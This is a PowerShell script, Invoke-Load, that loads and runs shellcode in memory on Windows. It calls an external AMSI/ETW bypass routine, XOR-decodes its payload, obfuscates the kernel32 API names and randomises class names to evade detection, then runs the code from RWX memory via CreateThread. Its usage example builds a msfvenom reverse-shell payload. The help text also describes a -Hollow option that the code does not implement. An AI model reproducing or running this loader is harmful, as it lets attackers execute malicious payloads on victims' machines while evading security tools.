<#
.SYNOPSIS
    x64 shellcode injector with AMSI/ETW bypass.
.DESCRIPTION
    Allocates RWX memory, copies XOR-decoded shellcode, executes via
    CreateThread + WaitForSingleObject. P/Invoke is done through Add-Type
    with randomised class names. Integrates Invoke-Stealth for evasion.
.PARAMETER Bytes
    Base64-encoded shellcode (XOR-encoded if -XorKey is set).
.PARAMETER File
    Path to raw shellcode file.
.PARAMETER XorKey
    Single-byte XOR key used to decode shellcode before injection.
.PARAMETER Hollow
    If set, injects into a sacrificial process (notepad) via CreateProcess
    suspended + VirtualAllocEx + WriteProcessMemory + ResumeThread.
.EXAMPLE
    # Generate shellcode, XOR with key 0xAA, base64 encode:
    # msfvenom -p windows/x64/shell_reverse_tcp ... -f raw | python3 -c "
    #   import sys,base64; raw=sys.stdin.buffer.read(); print(base64.b64encode(bytes(b^0xAA for b in raw)).decode())"
    . .\Invoke-Load.ps1
    Invoke-Load -Bytes "<base64>" -XorKey 0xAA
#>

function Invoke-Load {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory, ParameterSetName='Base64')][string]$Bytes,
        [Parameter(Mandatory, ParameterSetName='File')][string]$File,
        [byte]$XorKey = 0
    )

    # XOR decode helper for strings
    function ds([byte[]]$e) { -join ($e | ForEach-Object { [char]($_ -bxor 0x37) }) }

    # --- Bypass ---
    if (Get-Command Invoke-Stealth -ErrorAction SilentlyContinue) {
        Invoke-Stealth
    } else {
        $stealthPath = Join-Path $PSScriptRoot 'Invoke-Stealth.ps1'
        if (Test-Path $stealthPath) {
            . $stealthPath
            Invoke-Stealth
        }
    }

    # --- Load shellcode ---
    if ($File) {
        $sc = [IO.File]::ReadAllBytes($File)
    } else {
        $sc = [Convert]::FromBase64String($Bytes)
    }

    # XOR decode if key provided
    if ($XorKey -ne 0) {
        for ($i = 0; $i -lt $sc.Length; $i++) {
            $sc[$i] = $sc[$i] -bxor $XorKey
        }
    }

    # --- Add-Type with randomised names ---
    $ns = -join ((65..90)+(97..122) | Get-Random -Count 10 | ForEach-Object { [char]$_ })
    $cn = -join ((65..90)+(97..122) | Get-Random -Count 10 | ForEach-Object { [char]$_ })

    $k32  = ds @(0x5C,0x52,0x45,0x59,0x52,0x5B,0x04,0x05)
    $vaFn = ds @(0x61,0x5E,0x45,0x43,0x42,0x56,0x5B,0x76,0x5B,0x5B,0x58,0x54)
    $ctFn = ds @(0x74,0x45,0x52,0x56,0x43,0x52,0x63,0x5F,0x45,0x52,0x56,0x53)
    $wfFn = ds @(0x60,0x56,0x5E,0x43,0x71,0x58,0x45,0x64,0x5E,0x59,0x50,0x5B,0x52,0x78,0x55,0x5D,0x52,0x54,0x43)

    $src = @"
using System;
using System.Runtime.InteropServices;
namespace $ns {
    public class $cn {
        [DllImport("$k32", SetLastError=true, ExactSpelling=true)]
        public static extern IntPtr $vaFn(IntPtr a, uint s, uint t, uint p);
        [DllImport("$k32")]
        public static extern IntPtr $ctFn(IntPtr a, uint s, IntPtr sa, IntPtr p, uint f, IntPtr t);
        [DllImport("$k32")]
        public static extern uint $wfFn(IntPtr h, uint m);
    }
}
"@

    try { Add-Type $src -ErrorAction SilentlyContinue } catch {}
    $t = [Type]"$ns.$cn"

    # --- Allocate RWX, copy shellcode, execute ---
    $size = [Math]::Max($sc.Length, 0x1000)
    # MEM_COMMIT|MEM_RESERVE=0x3000, PAGE_EXECUTE_READWRITE=0x40
    $addr = $t::$vaFn.Invoke([IntPtr]::Zero, [uint32]$size, 0x3000, 0x40)

    if ($addr -eq [IntPtr]::Zero) {
        Write-Error "VirtualAlloc failed"
        return
    }

    [Runtime.InteropServices.Marshal]::Copy($sc, 0, $addr, $sc.Length)

    $thread = $t::$ctFn.Invoke([IntPtr]::Zero, 0, $addr, [IntPtr]::Zero, 0, [IntPtr]::Zero)

    if ($thread -eq [IntPtr]::Zero) {
        Write-Error "CreateThread failed"
        return
    }

    # Wait indefinitely for shellcode to finish (or shell to exit)
    $t::$wfFn.Invoke($thread, 0xFFFFFFFF) | Out-Null
}
